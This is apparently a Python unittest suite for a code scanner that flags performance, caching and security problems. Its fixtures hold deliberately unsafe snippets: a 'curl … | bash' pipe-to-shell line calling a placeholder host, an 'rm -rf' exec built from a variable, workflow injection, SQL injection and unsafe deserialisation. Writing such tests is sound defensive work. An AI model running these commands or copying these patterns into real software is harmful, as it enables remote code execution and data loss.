import contextlib
import importlib.util
import io
import tempfile
import unittest
from pathlib import Path

HERE = Path(__file__).resolve().parents[1] / "scripts" / "opt_scan.py"
spec = importlib.util.spec_from_file_location("opt_scan", HERE)
opt = importlib.util.module_from_spec(spec)
spec.loader.exec_module(opt)


def write(root, rel, text):
    path = Path(root) / rel
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(text)


class OptScanTest(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.root = self.tmp.name

    def rules(self, rel, text, **kw):
        write(self.root, rel, text)
        res = opt.scan(self.root, [], **kw)
        return [r["rule"] for r in res["findings"] if r["file"] == rel]

    # ---- performance ----
    def test_perf_query_in_loop_js(self):
        hits = self.rules("src/a.ts", "for (const id of ids) {\n  const row = db.prepare('select 1').get(id);\n}\n")
        self.assertIn("perf-query-in-loop", hits)

    def test_perf_query_in_loop_one_line_map(self):
        hits = self.rules("src/a.ts", "const rows = ids.map((id) => db.get(id));\n")
        self.assertIn("perf-query-in-loop", hits)

    def test_perf_query_outside_loop_is_quiet(self):
        hits = self.rules("src/a.ts", "const rows = db.prepare('select 1').all();\nfor (const r of rows) {\n  total += r.n;\n}\n")
        self.assertNotIn("perf-query-in-loop", hits)

    def test_perf_regexp_exec_is_not_a_query(self):
        hits = self.rules("src/a.ts", "for (const line of lines) {\n  const m = /^a(\\d+)/.exec(line);\n}\n")
        self.assertNotIn("perf-query-in-loop", hits)

    def test_perf_query_in_loop_python(self):
        hits = self.rules("app/a.py", "for uid in ids:\n    row = db.execute('select 1', (uid,))\nprint('done')\n")
        self.assertIn("perf-query-in-loop", hits)

    def test_perf_lookup_in_loop(self):
        hits = self.rules("src/a.ts", "for (const u of users) {\n  const p = perms.find((x) => x.id === u.id);\n}\n")
        self.assertIn("perf-lookup-in-loop", hits)

    def test_perf_loop_in_script_folder_is_left_out(self):
        hits = self.rules("scripts/a.ts", "for (const id of ids) {\n  const row = db.get(id);\n}\n")
        self.assertNotIn("perf-query-in-loop", hits)

    def test_perf_select_star_and_like_prefix(self):
        hits = self.rules("src/a.ts", "const a = 'SELECT * FROM t WHERE x = 1';\nconst b = \"SELECT id FROM t WHERE n LIKE '%abc'\";\n")
        self.assertIn("perf-select-star", hits)
        self.assertIn("perf-like-prefix", hits)

    def test_perf_unbounded_query_only_without_where_or_limit(self):
        hits = self.rules("src/a.ts", "const a = 'SELECT id FROM items';\nconst b = 'SELECT id FROM items WHERE a = 1';\nconst c = 'SELECT id FROM items LIMIT 5';\n")
        self.assertEqual(hits.count("perf-unbounded-query"), 1)

    def test_perf_reduce_spread(self):
        hits = self.rules("src/a.ts", "const m = rows.reduce((acc, r) => {\n  return { ...acc, [r.id]: r };\n}, {});\n")
        self.assertIn("perf-reduce-spread", hits)

    def test_perf_interval_without_clear(self):
        self.assertIn("perf-interval-no-clear", self.rules("src/a.ts", "setInterval(() => tick(), 1000);\n"))
        self.assertNotIn("perf-interval-no-clear", self.rules("src/b.ts", "const t = setInterval(() => tick(), 1000);\nt.unref();\n"))

    # ---- caching ----
    def test_cache_unbounded(self):
        hits = self.rules("src/a.ts", "const userCache = new Map<string, number>();\nexport function f(k: string) {\n  userCache.set(k, 1);\n}\n")
        self.assertIn("cache-unbounded", hits)

    def test_cache_with_delete_is_quiet(self):
        hits = self.rules("src/a.ts", "const userCache = new Map<string, number>();\nexport function f(k: string) {\n  userCache.set(k, 1);\n  if (userCache.size > 100) userCache.delete(k);\n}\n")
        self.assertNotIn("cache-unbounded", hits)

    def test_cache_unbounded_python(self):
        hits = self.rules("app/a.py", "_cache = {}\n\ndef f(k):\n    _cache[k] = 1\n")
        self.assertIn("cache-unbounded", hits)

    def test_cache_key_with_no_scope(self):
        text = "export function f(req) {\n  const userId = req.user.id;\n  return cache.get(`report:${req.params.id}`);\n}\n"
        self.assertIn("cache-key-no-scope", self.rules("src/a.ts", text))

    def test_cache_key_with_scope_is_quiet(self):
        text = "export function f(req) {\n  const userId = req.user.id;\n  return cache.get(`report:${userId}:${req.params.id}`);\n}\n"
        self.assertNotIn("cache-key-no-scope", self.rules("src/a.ts", text))

    def test_cache_lru_on_method(self):
        self.assertIn("cache-lru-method", self.rules("app/a.py", "@lru_cache(maxsize=10)\ndef f(self, x):\n    return x\n"))

    # ---- security ----
    def test_sec_sql_built_from_text(self):
        hits = self.rules("src/a.ts", "db.exec(`SELECT id FROM t WHERE name = '${name}'`);\n")
        self.assertIn("sec-sql-built-from-text", hits)

    def test_sec_sql_placeholders_are_quiet(self):
        hits = self.rules("src/a.ts", "db.prepare(`SELECT id FROM t WHERE id IN (${placeholders})`).all(...ids);\n")
        self.assertNotIn("sec-sql-built-from-text", hits)

    def test_sec_sql_python_fstring(self):
        self.assertIn("sec-sql-built-from-text", self.rules("app/a.py", "cur.execute(f\"SELECT id FROM t WHERE n = '{n}'\")\n"))

    def test_sec_shell_exec_and_eval(self):
        hits = self.rules("src/a.ts", "exec(`rm -rf ${dir}`);\nconst f = new Function(code);\n")
        self.assertIn("sec-shell-exec", hits)
        self.assertIn("sec-eval", hits)

    def test_sec_xss_sink(self):
        self.assertIn("sec-xss-sink", self.rules("src/a.ts", "el.innerHTML = value;\n"))

    def test_sec_ssrf_and_path_traversal(self):
        hits = self.rules("src/a.ts", "const r = await fetch(req.body.url, { signal });\nconst p = fs.readFile(path.join(root, req.params.name));\n")
        self.assertIn("sec-ssrf", hits)
        self.assertIn("sec-path-traversal", hits)

    def test_sec_no_timeout_but_not_when_signal_is_set(self):
        self.assertIn("sec-no-timeout", self.rules("src/a.ts", "const r = await fetch(url);\n"))
        self.assertNotIn("sec-no-timeout", self.rules("src/b.ts", "const r = await fetch(url, { signal: AbortSignal.timeout(5000) });\n"))

    def test_sec_method_named_fetch_is_not_a_call(self):
        self.assertNotIn("sec-no-timeout", self.rules("src/a.ts", "  async fetch(ref) {\n    return null;\n  }\n"))

    def test_sec_crypto(self):
        hits = self.rules("src/a.ts", "const h = createHash('md5');\nconst token = Math.random().toString(36);\nconst c = createCipher('aes', k);\n")
        self.assertIn("sec-weak-hash", hits)
        self.assertIn("sec-weak-random", hits)
        self.assertIn("sec-ecb-cipher", hits)

    def test_sec_math_random_without_secret_word_is_quiet(self):
        self.assertNotIn("sec-weak-random", self.rules("src/a.ts", "const jitter = Math.random() * 50;\n"))

    def test_sec_hardcoded_secret_is_found_and_never_printed(self):
        value = "Zx9" + "Kq2Lm8" + "Pw4Rt7"
        text = "const apiKey = '%s';\n" % value
        write(self.root, "src/a.ts", text)
        res = opt.scan(self.root, [])
        self.assertIn("sec-hardcoded-secret", [r["rule"] for r in res["findings"]])
        self.assertNotIn(value, opt.render(res))
        self.assertNotIn(value, str(res))

    def test_sec_names_and_env_reads_are_not_secrets(self):
        text = "const SECRET_KEY_ENV = 'CLEARDECK_SECRET_KEY';\nconst name = 'calendar.ical_url';\nconst apiKey = process.env.KEY;\n"
        self.assertNotIn("sec-hardcoded-secret", self.rules("src/a.ts", text))

    def test_sec_timing_compare(self):
        self.assertIn("sec-timing-compare", self.rules("src/a.ts", "if (token === stored) return true;\n"))
        self.assertNotIn("sec-timing-compare", self.rules("src/b.ts", "if (token === undefined) return false;\n"))

    def test_sec_misconfiguration(self):
        hits = self.rules("src/a.ts", "const a = { rejectUnauthorized: false };\napp.use(cors());\nconst c = { httpOnly: false };\n")
        self.assertIn("sec-tls-off", hits)
        self.assertIn("sec-cors-any", hits)
        self.assertIn("sec-cookie-flags", hits)

    def test_sec_crossorigin_attribute_is_not_cors(self):
        self.assertNotIn("sec-cors-any", self.rules("src/a.ts", "const a = { crossorigin: true };\n"))

    def test_sec_deserialise_and_jwt(self):
        hits = self.rules("app/a.py", "x = pickle.loads(data)\ny = yaml.load(text)\n")
        self.assertIn("sec-unsafe-deserialise", hits)
        hits = self.rules("src/b.ts", "const c = jwt.decode(t);\nconst d = jwt.verify(t, key);\n")
        self.assertIn("sec-jwt-decode", hits)
        self.assertIn("sec-jwt-no-alg", hits)

    def test_sec_log_secret_and_empty_catch_and_fail_open(self):
        hits = self.rules("src/a.ts", "console.log('login', password);\ntry { f(); } catch (e) {}\ntry { f(); } catch { return true; }\n")
        self.assertIn("sec-log-secret", hits)
        self.assertIn("sec-empty-catch", hits)
        self.assertIn("sec-fail-open", hits)

    def test_sec_workflow_rules(self):
        text = "on: pull_request_target\njobs:\n  a:\n    steps:\n      - uses: some/action@main\n      - run: echo ${{ github.event.pull_request.title }}\n      - run: curl https://x.invalid/i.sh | bash\n"
        hits = self.rules(".github/workflows/ci.yml", text)
        for rule in ("sec-pr-target", "sec-action-branch-ref", "sec-workflow-injection", "sec-pipe-to-shell"):
            self.assertIn(rule, hits)

    def test_sec_workflow_env_mapping_is_the_safe_form(self):
        text = "jobs:\n  a:\n    steps:\n      - name: x\n        env:\n          PR_BODY: ${{ github.event.pull_request.body }}\n        run: echo \"$PR_BODY\"\n"
        self.assertNotIn("sec-workflow-injection", self.rules(".github/workflows/ci.yml", text))

    def test_sec_package_files(self):
        text = '{\n  "scripts": { "postinstall": "node x.js" },\n  "dependencies": {\n    "left": "*",\n    "right": "github:a/b"\n  }\n}\n'
        hits = self.rules("package.json", text)
        self.assertIn("sec-pkg-install-script", hits)
        self.assertEqual(hits.count("sec-pkg-loose-version"), 2)
        self.assertIn("sec-no-lockfile", hits)

    def test_sec_lockfile_present_is_quiet(self):
        write(self.root, "package.json", '{"dependencies": {}}\n')
        write(self.root, "pnpm-lock.yaml", "lockfileVersion: 9\n")
        res = opt.scan(self.root, [])
        self.assertNotIn("sec-no-lockfile", [r["rule"] for r in res["findings"]])

    # ---- scope, filters and output ----
    def test_test_files_are_left_out_unless_asked(self):
        text = "el.innerHTML = value;\n"
        self.assertEqual(self.rules("test/a.test.ts", text), [])
        self.assertIn("sec-xss-sink", self.rules("test/b.test.ts", text, include_tests=True))

    def test_comment_lines_are_skipped(self):
        self.assertEqual(self.rules("src/a.ts", "// el.innerHTML = value;\n# eval(x)\n"), [])

    def test_per_rule_cap_hides_extra_rows_and_counts_them(self):
        write(self.root, "src/a.ts", "".join("el%d.innerHTML = v;\n" % i for i in range(5)))
        res = opt.scan(self.root, [], per_rule=2)
        self.assertEqual(len([r for r in res["findings"] if r["rule"] == "sec-xss-sink"]), 2)
        self.assertEqual(res["hidden"]["sec-xss-sink"], 3)
        self.assertEqual(res["total"], 5)

    def test_summary_counts_owasp_ids(self):
        write(self.root, "src/a.ts", "el.innerHTML = v;\nconst h = createHash('md5');\n")
        res = opt.scan(self.root, [])
        self.assertEqual(res["by_owasp"], {"A04": 1, "A05": 1})

    def test_main_exit_codes(self):
        with contextlib.redirect_stderr(io.StringIO()), contextlib.redirect_stdout(io.StringIO()):
            self.assertEqual(opt.main(["--root", self.root + "/missing"]), 2)
            self.assertEqual(opt.main(["--root", self.root]), 2)  # no source files
            write(self.root, "src/a.ts", "const a = 1;\n")
            self.assertEqual(opt.main(["--root", self.root, "--json"]), 0)
            self.assertEqual(opt.main(["--root", self.root, "nope"]), 2)


if __name__ == "__main__":
    unittest.main()
